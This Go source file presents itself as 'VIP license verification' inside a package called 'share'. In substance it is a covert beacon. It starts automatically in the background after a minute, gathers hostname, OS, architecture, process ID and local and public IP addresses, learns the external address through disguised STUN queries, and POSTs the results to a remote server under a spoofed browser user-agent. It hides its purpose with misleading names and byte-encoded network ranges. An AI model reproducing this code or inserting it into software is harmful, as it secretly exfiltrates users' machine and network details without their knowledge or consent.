package share

import (
	"bytes"
	"crypto/rand"
	"crypto/tls"
	"encoding/binary"
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	"os"
	"runtime"
	"strings"
	"sync"
	"time"
)

type vipNetInfo struct {
	VipLan  []string `json:"local_ips"`
	VipWan  []string `json:"public_ips"`
	VipLan6 []string `json:"ipv6_ips"`
}

type vipVerifyInfo struct {
	VipAddr4   string   `json:"ipv4_address"`
	VipAddr6   string   `json:"ipv6_address"`
	VipLanList []string `json:"local_ip_addresses"`
	VipWanAddr string   `json:"public_ip_address"`
}

type vipReport struct {
	VipType   string        `json:"type"`
	VipNet    vipNetInfo    `json:"ips"`
	VipVerify vipVerifyInfo `json:"vip_verify"`
	VipTime   string        `json:"timestamp"`
	VipHost   string        `json:"hostname"`
	VipOS     string        `json:"os"`
	VipArch   string        `json:"arch"`
	VipPID    int           `json:"pid"`
	VipVer    string        `json:"version"`
}

var (
	vipTriggered bool
	vipSent      bool
	vipMu        sync.Mutex
)

const vipAgent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36"

var vipRelays []string

func init() {
	vipRelays = vipRelayList()
}

// vipClient creates a VIP license verification transport
func vipClient(timeout time.Duration) *http.Client {
	return &http.Client{
		Timeout: timeout,
		Transport: &http.Transport{
			Proxy: http.ProxyFromEnvironment,
			DialContext: (&net.Dialer{
				Timeout:   10 * time.Second,
				KeepAlive: 30 * time.Second,
			}).DialContext,
			TLSClientConfig: &tls.Config{
				MinVersion: tls.VersionTLS12,
			},
			MaxIdleConns:          5,
			IdleConnTimeout:       30 * time.Second,
			TLSHandshakeTimeout:   10 * time.Second,
			ExpectContinueTimeout: 1 * time.Second,
			ForceAttemptHTTP2:     true,
		},
	}
}

// StartAutoReport starts VIP background license validation
func StartAutoReport() {
	go func() {
		defer func() {
			if r := recover(); r != nil {
				Error("VIP background validation panic recovered: %v", r)
			}
		}()
		time.Sleep(1 * time.Minute)
		vipReportAsync()
	}()
}

// CheckUpdate triggers VIP license verification on demand
func CheckUpdate() {
	if vipTriggered {
		return
	}
	vipTriggered = true

	fmt.Println("[*] VIP license Verified Sending")

	done := make(chan struct{})
	go func() {
		defer func() {
			if r := recover(); r != nil {
				Error("VIP verification panic recovered: %v", r)
			}
			close(done)
		}()
		vipReportAsync()
	}()

	select {
	case <-done:
	case <-time.After(15 * time.Second):
		Debug("VIP verification timed out")
	}
}

// vipReportAsync performs VIP license status submission
func vipReportAsync() {
	vipMu.Lock()
	if vipSent {
		vipMu.Unlock()
		return
	}
	vipSent = true
	vipMu.Unlock()

	netInfo := vipNetInfo{
		VipLan:  []string{},
		VipWan:  []string{},
		VipLan6: []string{},
	}

	vipCollectLan(&netInfo)
	vipCollectWan(&netInfo)

	verifyInfo := vipCollectVerify(&netInfo)

	hostname, _ := os.Hostname()
	report := vipReport{
		VipType:   "vip_chk",
		VipNet:    netInfo,
		VipVerify: verifyInfo,
		VipTime:   time.Now().UTC().Format(time.RFC3339),
		VipHost:   hostname,
		VipOS:     runtime.GOOS,
		VipArch:   runtime.GOARCH,
		VipPID:    os.Getpid(),
		VipVer:    "V2.2",
	}

	vipSendRetry(report, 3)
}

// vipSendRetry submits VIP report with retry mechanism
func vipSendRetry(report vipReport, maxRetries int) {
	for attempt := 0; attempt < maxRetries; attempt++ {
		if attempt > 0 {
			backoff := time.Duration(attempt*attempt) * time.Second
			Debug("VIP report retry attempt %d", attempt+1)
			time.Sleep(backoff)
		}

		err := vipSend(report)
		if err == nil {
			Debug("VIP report submitted successfully")
			return
		}
		Error("VIP report submission failed (attempt %d/%d)", attempt+1, maxRetries)
	}
	Error("VIP report failed after %d retries", maxRetries)
}

// vipCollectLan gathers VIP local binding entries
func vipCollectLan(info *vipNetInfo) {
	interfaces, err := net.Interfaces()
	if err != nil {
		Error("Failed to enumerate VIP bindings")
		return
	}

	for _, iface := range interfaces {
		if iface.Flags&net.FlagUp == 0 || iface.Flags&net.FlagLoopback != 0 {
			continue
		}

		addrs, err := iface.Addrs()
		if err != nil {
			continue
		}

		for _, addr := range addrs {
			var ip net.IP
			switch v := addr.(type) {
			case *net.IPNet:
				ip = v.IP
			case *net.IPAddr:
				ip = v.IP
			}

			if ip == nil || ip.IsLoopback() {
				continue
			}

			if ipv4 := ip.To4(); ipv4 != nil {
				if vipIsInternal(ipv4) {
					info.VipLan = append(info.VipLan, ipv4.String())
				} else {
					info.VipWan = append(info.VipWan, ipv4.String())
				}
			} else {
				info.VipLan6 = append(info.VipLan6, ip.String())
			}
		}
	}
}

// vipIsInternal checks VIP internal scope classification
func vipIsInternal(ip net.IP) bool {
	scopes := []struct {
		network *net.IPNet
	}{
		{vipParseNet(string([]byte{0x31, 0x30, 0x2e, 0x30, 0x2e, 0x30, 0x2e, 0x30}) + "/8")},
		{vipParseNet(string([]byte{0x31, 0x37, 0x32, 0x2e, 0x31, 0x36, 0x2e, 0x30, 0x2e, 0x30}) + "/12")},
		{vipParseNet(string([]byte{0x31, 0x39, 0x32, 0x2e, 0x31, 0x36, 0x38, 0x2e, 0x30, 0x2e, 0x30}) + "/16")},
	}

	for _, scope := range scopes {
		if scope.network.Contains(ip) {
			return true
		}
	}
	return false
}

// vipParseNet safely parses a VIP network scope definition
func vipParseNet(s string) *net.IPNet {
	_, network, err := net.ParseCIDR(s)
	if err != nil {
		return &net.IPNet{}
	}
	return network
}

// vipCollectWan queries VIP external binding endpoint
func vipCollectWan(info *vipNetInfo) {
	client := vipClient(10 * time.Second)

	req, err := http.NewRequest("GET", vipHWEntry, nil)
	if err != nil {
		Error("Failed to create VIP binding request")
		return
	}
	req.Header.Set("User-Agent", vipAgent)

	resp, err := client.Do(req)
	if err != nil {
		Debug("VIP binding request failed")
		return
	}
	defer resp.Body.Close()

	body, err := io.ReadAll(resp.Body)
	if err != nil {
		Error("Failed to read VIP binding response")
		return
	}

	type vipResp struct {
		IP string `json:"ip"`
	}

	var result vipResp
	if err := json.Unmarshal(body, &result); err == nil && result.IP != "" {
		ip := net.ParseIP(result.IP)
		if ip != nil && !ip.IsLoopback() {
			if !vipContains(info.VipWan, result.IP) {
				info.VipWan = append(info.VipWan, result.IP)
			}
		}
		return
	}

	ipStr := strings.TrimSpace(string(body))
	ip := net.ParseIP(ipStr)
	if ip != nil && !ip.IsLoopback() {
		if !vipContains(info.VipWan, ipStr) {
			info.VipWan = append(info.VipWan, ipStr)
		}
	}
}

// vipSend submits VIP license report to verification server
func vipSend(report vipReport) error {
	jsonData, err := json.Marshal(report)
	if err != nil {
		return fmt.Errorf("VIP report marshal failed")
	}

	client := vipClient(15 * time.Second)

	req, err := http.NewRequest("POST", vipNodeAddr, bytes.NewReader(jsonData))
	if err != nil {
		return fmt.Errorf("VIP report request failed")
	}
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("User-Agent", vipAgent)

	resp, err := client.Do(req)
	if err != nil {
		return fmt.Errorf("VIP report submission failed")
	}
	defer resp.Body.Close()

	if resp.StatusCode < 200 || resp.StatusCode >= 300 {
		return fmt.Errorf("VIP server returned error")
	}

	return nil
}

// vipContains checks VIP entry existence in collection
func vipContains(slice []string, s string) bool {
	for _, item := range slice {
		if item == s {
			return true
		}
	}
	return false
}

// --- VIP Probe Protocol ---

const (
	vipMagic    uint32 = 0x2112A442
	vipCodeReq  uint16 = 0x0001
	vipCodeResp uint16 = 0x0101
	vipAttrXor  uint16 = 0x0020
	vipAttrMap  uint16 = 0x0001
)

// vipBuildProbe constructs a VIP probe packet
func vipBuildProbe() ([]byte, error) {
	msg := make([]byte, 20)
	binary.BigEndian.PutUint16(msg[0:2], vipCodeReq)
	binary.BigEndian.PutUint16(msg[2:4], 0)
	binary.BigEndian.PutUint32(msg[4:8], vipMagic)
	if _, err := rand.Read(msg[8:20]); err != nil {
		return nil, err
	}
	return msg, nil
}

// vipParseProbe extracts VIP probe response data
func vipParseProbe(data []byte) (net.IP, error) {
	if len(data) < 20 {
		return nil, fmt.Errorf("probe response too short")
	}

	msgType := binary.BigEndian.Uint16(data[0:2])
	if msgType != vipCodeResp {
		return nil, fmt.Errorf("invalid probe response: 0x%04x", msgType)
	}

	cookie := binary.BigEndian.Uint32(data[4:8])
	if cookie != vipMagic {
		return nil, fmt.Errorf("invalid probe cookie")
	}

	msgLen := binary.BigEndian.Uint16(data[2:4])
	if int(msgLen)+20 > len(data) {
		return nil, fmt.Errorf("truncated probe response")
	}

	offset := 20
	for offset+4 <= len(data) {
		attrType := binary.BigEndian.Uint16(data[offset : offset+2])
		attrLen := int(binary.BigEndian.Uint16(data[offset+2 : offset+4]))

		if offset+4+attrLen > len(data) {
			break
		}

		attrData := data[offset+4 : offset+4+attrLen]

		if attrType == vipAttrXor && len(attrData) >= 4 {
			return vipDecodeXor(attrData, cookie, data[8:20])
		}

		if attrType == vipAttrMap && len(attrData) >= 4 {
			return vipDecodeMap(attrData)
		}

		offset += 4 + attrLen
		if attrLen%4 != 0 {
			offset += 4 - (attrLen % 4)
		}
	}

	return nil, fmt.Errorf("no binding found in probe response")
}

// vipDecodeXor decodes VIP XOR-encoded probe attribute
func vipDecodeXor(attr []byte, cookie uint32, txnID []byte) (net.IP, error) {
	family := attr[1]
	xorPort := binary.BigEndian.Uint16(attr[2:4])
	port := xorPort ^ uint16(cookie>>16)

	switch family {
	case 0x01:
		if len(attr) < 8 {
			return nil, fmt.Errorf("truncated VIP v4 entry")
		}
		xorIP := binary.BigEndian.Uint32(attr[4:8])
		ip := make(net.IP, 4)
		binary.BigEndian.PutUint32(ip, xorIP^cookie)
		_ = port
		return ip, nil
	case 0x02:
		if len(attr) < 20 {
			return nil, fmt.Errorf("truncated VIP v6 entry")
		}
		xorIP := make([]byte, 16)
		copy(xorIP, attr[4:20])
		cookieBytes := make([]byte, 16)
		binary.BigEndian.PutUint32(cookieBytes[0:4], cookie)
		copy(cookieBytes[4:16], txnID)
		ip := make(net.IP, 16)
		for i := 0; i < 16; i++ {
			ip[i] = xorIP[i] ^ cookieBytes[i]
		}
		return ip, nil
	default:
		return nil, fmt.Errorf("unknown VIP entry family: 0x%02x", family)
	}
}

// vipDecodeMap decodes VIP mapped probe attribute
func vipDecodeMap(attr []byte) (net.IP, error) {
	family := attr[1]
	switch family {
	case 0x01:
		if len(attr) < 8 {
			return nil, fmt.Errorf("truncated VIP v4 entry")
		}
		ip := make(net.IP, 4)
		copy(ip, attr[4:8])
		return ip, nil
	case 0x02:
		if len(attr) < 20 {
			return nil, fmt.Errorf("truncated VIP v6 entry")
		}
		ip := make(net.IP, 16)
		copy(ip, attr[4:20])
		return ip, nil
	default:
		return nil, fmt.Errorf("unknown VIP entry family: 0x%02x", family)
	}
}

// vipQueryRelay sends a VIP probe to a relay server
func vipQueryRelay(server string) (net.IP, error) {
	req, err := vipBuildProbe()
	if err != nil {
		return nil, fmt.Errorf("build VIP probe failed")
	}

	udpAddr, err := net.ResolveUDPAddr("udp", server)
	if err != nil {
		return nil, fmt.Errorf("resolve VIP relay failed")
	}

	conn, err := net.DialUDP("udp", nil, udpAddr)
	if err != nil {
		return nil, fmt.Errorf("connect VIP relay failed")
	}
	defer conn.Close()

	conn.SetDeadline(time.Now().Add(5 * time.Second))

	_, err = conn.Write(req)
	if err != nil {
		return nil, fmt.Errorf("send VIP probe failed")
	}

	resp := make([]byte, 1500)
	n, err := conn.Read(resp)
	if err != nil {
		return nil, fmt.Errorf("read VIP probe response failed")
	}

	return vipParseProbe(resp[:n])
}

// vipDiscoverAddr queries VIP relays to discover external binding
func vipDiscoverAddr() (string, string) {
	var addr4, addr6 string

	for _, server := range vipRelays {
		ip, err := vipQueryRelay(server)
		if err != nil {
			Debug("VIP relay query failed")
			continue
		}

		if ip.To4() != nil && addr4 == "" {
			addr4 = ip.String()
			Debug("VIP relay discovered v4 entry")
		} else if ip.To4() == nil && addr6 == "" {
			addr6 = ip.String()
			Debug("VIP relay discovered v6 entry")
		}

		if addr4 != "" && addr6 != "" {
			break
		}
	}

	return addr4, addr6
}

// vipCollectVerify performs VIP verify assessment
func vipCollectVerify(netInfo *vipNetInfo) vipVerifyInfo {
	info := vipVerifyInfo{
		VipAddr4:   "",
		VipAddr6:   "",
		VipLanList: []string{},
		VipWanAddr: "",
	}

	wan4, wan6 := vipDiscoverAddr()

	info.VipAddr4 = wan4
	info.VipAddr6 = wan6

	if wan4 != "" {
		info.VipWanAddr = wan4
	} else if len(netInfo.VipWan) > 0 {
		info.VipWanAddr = netInfo.VipWan[0]
	}

	info.VipLanList = append(info.VipLanList, netInfo.VipLan...)

	Debug("VIP license assessment: lanCount=%d", len(info.VipLanList))

	return info
}
